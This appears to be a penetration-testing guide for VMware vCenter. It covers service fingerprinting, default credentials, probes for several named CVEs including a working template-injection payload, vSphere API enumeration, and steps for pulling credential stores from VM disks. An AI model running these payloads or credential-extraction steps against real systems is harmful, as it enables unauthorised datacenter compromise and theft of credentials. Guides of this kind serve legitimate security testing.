# VMware vCenter Security Testing

## Overview

VMware vCenter Server manages ESXi hosts and VMs centrally. Vulnerabilities here mean full datacenter compromise. vCenter is a prime target in enterprise engagements.

## Reconnaissance

### Service Discovery
```bash
# Common vCenter ports
nmap -sV -p 443,80,8080,9443,5480,7080,7443 <target>

# vCenter HTTPS fingerprint
curl -sk https://<target>/sdk | grep -i vmware
curl -sk https://<target>/mob/           # Managed Object Browser
curl -sk https://<target>/ui/            # vSphere Client
curl -sk https://<target>:5480/          # vCenter Server Appliance Management Interface (VAMI)
```

### Version Identification
```bash
# From SOAP API
curl -sk 'https://<target>/sdk' -H 'Content-Type: text/xml' \
  -d '<?xml version="1.0"?><SOAP-ENV:Envelope><SOAP-ENV:Body>
  <RetrieveServiceContent xmlns="urn:vim25"/></SOAP-ENV:Body></SOAP-ENV:Envelope>'

# From web UI — check page source for build number
curl -sk https://<target>/ui/ | grep -i "build\|version"
```

## Authentication Testing

### Default Credentials
```
admin / VMware1!
administrator@vsphere.local / VMware1!
root / vmware
root / password
```

### SSO Login Brute Force
vCenter uses SSO (Single Sign-On) at `https://<target>/sso-adminserver/`

```bash
# SSO endpoint
POST /sts/STSService/vsphere.local
```

### CVE-2021-21985 / CVE-2021-21986 (vCenter Pre-auth RCE)
```bash
# Check if vulnerable
curl -sk 'https://<target>/ui/vropspluginui/rest/services/uploadova' -X POST

# Exploit: upload malicious OVA via plugin endpoint
# Use metasploit: exploit/multi/misc/vmware_vcenter_uploadova_rce
```

### CVE-2021-22005 (Arbitrary File Upload → RCE)
Affects vCenter 6.5, 6.7, 7.0 prior to 7.0 U2d.
```bash
# Check if analytics service is exposed
curl -sk 'https://<target>/analytics/telemetry/ph/api/hyper/send?_c=&_i=test'
```

### CVE-2022-22954 (Server-Side Template Injection → RCE)
```bash
# SSTI in VMware Workspace ONE Access / Identity Manager
curl -k 'https://<target>/catalog-portal/ui/oauth/verify?error=&deviceUdid=%24%7B%22freemarker.template.utility.Execute%22%3Fnew()(%22id%22)%7D'
```

## Post-Authentication Testing

### Managed Object Browser (MOB)
```
https://<target>/mob/
# Default blocked in newer versions, but check
# Admin → Settings → Managed Object Browser

# Useful MOB paths:
/mob/?moid=ha-host&doPath=config.network
/mob/?moid=ha-host&doPath=config.storageDevice
```

### vSphere API Enumeration
```python
from pyVmomi import vim, connect

si = connect.SmartConnect(host="<vcenter>", user="admin", pwd="VMware1!")
content = si.RetrieveContent()

# List all VMs
container = content.viewManager.CreateContainerView(
    content.rootFolder, [vim.VirtualMachine], True)
for vm in container.view:
    print(f"VM: {vm.name}, IP: {vm.guest.ipAddress}")
```

### Enumerate Credentials in VM Config
```bash
# vCenter stores vApp/OVF properties which may include credentials
# Check via API: vm.config.vAppConfig.property[]
# Or via MOB: /mob/?moid=vm-XX&doPath=config.vAppConfig
```

## Lateral Movement from vCenter

### VM Credential Access
If you have vCenter admin:
1. Take snapshot of target VM
2. Mount the VMDK
3. Extract SAM/NTDS.dit or /etc/shadow
4. Run secretsdump on the mounted disk

### vCenter as Pivot
```bash
# vCenter has network access to all ESXi hosts
# ESXi management interface often 192.168.X.1
# Use vCenter as pivot for ESXi direct exploitation
ssh root@<vcenter_appliance> -p 22
# Then pivot to ESXi hosts
```

### ESXi Shell from vCenter
If SSH enabled on ESXi:
```bash
ssh root@<esxi-host>
# Full host access — can pause/snapshot/delete all VMs
```

## vCenter Appliance (VCSA) Testing

### VAMI Interface (Port 5480)
```bash
# VAMI admin credentials
curl -k -u root:vmware https://<target>:5480/rest/appliance/system/version

# Check for auth bypass
curl -k https://<target>:5480/rest/appliance/networking/interfaces
```

### CVE-2021-22015 (Local Privilege Escalation)
Misconfiguration in `/usr/lib/vmware-vmon/java-wrapper-vmon` allows local privilege escalation on VCSA.

## Reporting Impact

vCenter compromise = complete datacenter takeover:
- Access to all virtual machines
- Exfiltrate VM disk images (sensitive data, credentials)
- Deploy ransomware to all VMs simultaneously
- Pivot to entire internal network
- Persistent backdoors via VM modification

## Tools

- `pyVmomi` — VMware vSphere API Python SDK
- `vcrack` — vCenter credential brute forcer
- Metasploit modules: `auxiliary/scanner/vmware/`, `exploit/multi/misc/vmware_*`
- `govmomi` — Go CLI for vSphere API
- Impacket for post-exploitation after credential extraction
